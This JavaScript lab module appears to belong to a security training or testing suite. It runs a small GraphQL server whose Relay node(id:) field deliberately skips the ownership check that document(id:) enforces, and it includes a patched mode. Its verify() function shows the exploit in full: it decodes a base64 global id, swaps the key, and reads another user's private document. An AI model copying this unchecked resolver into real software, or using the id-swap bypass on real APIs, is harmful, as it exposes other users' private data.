// Reference lab: a GraphQL API where document(id:) checks ownership in its resolver, but the
// Relay node(id:) field fetches any object by global id without that check.
// Vulnerable: node(id: <someone else's Document id>) returns it. Patched: the check lives in
// the Document loader, so every path to a Document enforces it.
// Includes a small GraphQL executor (no dependencies): fields, aliases, arguments,
// variables, inline fragments, __typename, and a static introspection answer.
import { client, json, parseBody, serve, sessions } from './_kit.mjs';

export const meta = { playbook: 'graphql-relay-node-authz-bypass' };
const USERS = new Map([['alex', { password: 'alex-ref-2026' }]]);
const DOCS = new Map([
  ['1', { id: '1', owner: 'alex', title: 'Alex onboarding notes', body: 'welcome' }],
  ['2', { id: '2', owner: 'blair', title: 'Board memo', body: 'BLAIR-PRIVATE-MEMO-MARKER' }],
]);
const gid = (type, id) => Buffer.from(`${type}:${id}`).toString('base64');
const fromGid = (g) => Buffer.from(String(g), 'base64').toString('utf8').split(':');

// ---- a minimal GraphQL query parser ----------------------------------------------
function tokenize(src) {
  const re = /\s+|#[^\n]*|,|(\.\.\.|[{}()\[\]:!$=@])|("(?:[^"\\]|\\.)*")|(-?\d+(?:\.\d+)?)|([_A-Za-z][_0-9A-Za-z]*)/gy;
  const out = [];
  let m;
  while (re.lastIndex < src.length) {
    const at = re.lastIndex;
    if (!(m = re.exec(src)) || re.lastIndex === at) throw new Error(`Syntax Error: unexpected character at ${at}`);
    if (m[1]) out.push({ k: 'p', v: m[1] });
    else if (m[2]) out.push({ k: 's', v: JSON.parse(m[2]) });
    else if (m[3]) out.push({ k: 'n', v: Number(m[3]) });
    else if (m[4]) out.push({ k: 'name', v: m[4] });
  }
  return out;
}
function parse(src) {
  const t = tokenize(src);
  let i = 0;
  const peek = (v) => t[i] && t[i].v === v && (t[i].k === 'p' || t[i].k === 'name');
  const eat = (v) => {
    if (!peek(v)) throw new Error(`Syntax Error: expected "${v}"`);
    i++;
  };
  const name = () => {
    if (t[i]?.k !== 'name') throw new Error('Syntax Error: expected a name');
    return t[i++].v;
  };
  const value = () => {
    const tok = t[i++];
    if (!tok) throw new Error('Syntax Error: unexpected end');
    if (tok.v === '$') return { variable: name() };
    if (tok.k === 's' || tok.k === 'n') return tok.v;
    if (tok.k === 'name') return tok.v === 'true' ? true : tok.v === 'false' ? false : tok.v === 'null' ? null : tok.v;
    throw new Error('Syntax Error: unsupported value');
  };
  const selectionSet = () => {
    eat('{');
    const sel = [];
    while (!peek('}')) {
      if (peek('...')) {
        i++;
        eat('on');
        sel.push({ on: name(), selections: selectionSet() });
        continue;
      }
      let alias = name();
      let fname = alias;
      if (peek(':')) {
        i++;
        fname = name();
      }
      const args = {};
      if (peek('(')) {
        i++;
        while (!peek(')')) {
          const a = name();
          eat(':');
          args[a] = value();
        }
        i++;
      }
      sel.push({ alias, name: fname, args, selections: peek('{') ? selectionSet() : undefined });
    }
    i++;
    return sel;
  };
  if (peek('query')) {
    i++;
    if (t[i]?.k === 'name') i++;
    if (peek('(')) while (!peek(')') || (i++, false)) i++; // skip variable definitions
  }
  if (peek('mutation')) throw new Error('mutations are not supported');
  return selectionSet();
}

// ---- schema + execution ------------------------------------------------------------
const INTROSPECTION = {
  queryType: { name: 'Query' },
  types: [
    { kind: 'OBJECT', name: 'Query', fields: [{ name: 'me' }, { name: 'document' }, { name: 'node' }] },
    { kind: 'INTERFACE', name: 'Node', fields: [{ name: 'id' }] },
    { kind: 'OBJECT', name: 'User', fields: [{ name: 'id' }, { name: 'username' }, { name: 'documents' }] },
    { kind: 'OBJECT', name: 'Document', fields: [{ name: 'id' }, { name: 'title' }, { name: 'body' }, { name: 'owner' }] },
  ],
};

function makeResolvers(patched, viewer) {
  const loadDocument = (id, { enforce }) => {
    const d = DOCS.get(id);
    if (!d) return null;
    if ((enforce || patched) && d.owner !== viewer) throw new Error('not authorized to view this document');
    return { __typename: 'Document', ...d, id: gid('Document', d.id) };
  };
  return {
    Query: {
      me: () => ({ __typename: 'User', id: gid('User', viewer), username: viewer }),
      document: ({ id }) => {
        const [type, raw] = fromGid(id);
        return type === 'Document' ? loadDocument(raw, { enforce: true }) : null;
      },
      // Relay: fetch any object by global id; the authorization lives in document(id:) only
      node: ({ id }) => {
        const [type, raw] = fromGid(id);
        if (type === 'Document') return loadDocument(raw, { enforce: false });
        if (type === 'User') return { __typename: 'User', id, username: raw };
        return null;
      },
      __schema: () => INTROSPECTION,
    },
    User: { documents: (u) => [...DOCS.values()].filter((d) => d.owner === u.username).map((d) => loadDocument(d.id, { enforce: true })) },
    Document: { owner: (d) => ({ __typename: 'User', id: gid('User', d.owner), username: d.owner }) },
  };
}

function execute(selections, obj, typename, resolvers, vars, errors, path) {
  const out = {};
  for (const s of selections) {
    if (s.on) {
      if (s.on === typename || (s.on === 'Node' && obj?.id)) Object.assign(out, execute(s.selections, obj, typename, resolvers, vars, errors, path));
      continue;
    }
    const key = s.alias;
    if (s.name === '__typename') {
      out[key] = typename;
      continue;
    }
    const args = Object.fromEntries(Object.entries(s.args).map(([k, v]) => [k, v && typeof v === 'object' && 'variable' in v ? vars[v.variable] : v]));
    try {
      const r = resolvers[typename]?.[s.name];
      let val = r ? r(typename === 'Query' ? args : obj, args) : obj?.[s.name];
      if (val === undefined) {
        if (typename !== 'Query' && !resolvers[typename]?.[s.name] && obj && !(s.name in obj)) throw new Error(`Cannot query field "${s.name}" on type "${typename}".`);
        val = null;
      }
      const sub = (v) => (v && typeof v === 'object' && s.selections ? execute(s.selections, v, v.__typename ?? typename, resolvers, vars, errors, [...path, key]) : v);
      out[key] = s.selections ? (Array.isArray(val) ? val.map(sub) : sub(val)) : val;
    } catch (e) {
      errors.push({ message: e.message, path: [...path, key] });
      out[key] = null;
    }
  }
  return out;
}

export function start({ patched }) {
  const auth = sessions(USERS);
  return serve((req, res, url, raw) => {
    const { body } = parseBody(req, raw);
    if (req.method === 'POST' && url.pathname === '/api/login') {
      const token = auth.login(body);
      return token ? json(res, 200, { token }) : json(res, 401, { error: 'invalid credentials' });
    }
    if (url.pathname !== '/graphql') return json(res, 404, { error: 'not found' });
    if (req.method !== 'POST' || typeof body?.query !== 'string') return json(res, 400, { errors: [{ message: 'Must provide query string.' }] });
    const user = auth.user(req);
    if (!user) return json(res, 401, { errors: [{ message: 'login required' }] });
    let selections;
    try {
      selections = parse(body.query);
    } catch (e) {
      return json(res, 400, { errors: [{ message: e.message }] });
    }
    const errors = [];
    const data = execute(selections, {}, 'Query', makeResolvers(patched, user.name), body.variables ?? {}, errors, []);
    return json(res, 200, errors.length ? { data, errors } : { data });
  });
}

export async function verify(base) {
  const http = client(base);
  const token = (await http('POST', '/api/login', { body: { username: 'alex', password: 'alex-ref-2026' } })).json.token;
  const gql = (query, variables) => http('POST', '/graphql', { token, body: { query, variables } });
  const intro = await gql('{ __schema { queryType { name } types { kind name } } }');
  const mine = await gql('query Mine { me { username documents { id title } } }');
  const ownId = mine.json?.data?.me?.documents?.[0]?.id;
  // the id is base64("Document:1"): decode, change the key, re-encode
  const victimId = Buffer.from(Buffer.from(ownId ?? '', 'base64').toString().replace(/:\d+$/, ':2')).toString('base64');
  const ctl = await gql('query ($id: ID!) { document(id: $id) { title body } }', { id: victimId });
  const hit = await gql('query ($id: ID!) { n: node(id: $id) { __typename id ... on Document { title body } } }', { id: victimId });
  return {
    control: mine.json?.data?.me?.documents?.length === 1 && ctl.json?.data?.document === null && /not authorized/.test(ctl.text),
    controlEvidence: `introspection lists Node: ${intro.text.includes('"INTERFACE","name":"Node"') || intro.text.includes('"name":"Node"')}; document(id: victim) → ${ctl.json?.errors?.[0]?.message}`,
    ok: hit.json?.data?.n?.body === 'BLAIR-PRIVATE-MEMO-MARKER',
    evidence: `node(id: ${victimId}) → ${hit.json?.data?.n ? `${hit.json.data.n.__typename} "${hit.json.data.n.title}"` : hit.json?.errors?.[0]?.message}`,
    steps: ['map-schema', 'decode-global-ids', 'baseline-control', 'alternate-paths', 'verify'],
  };
}
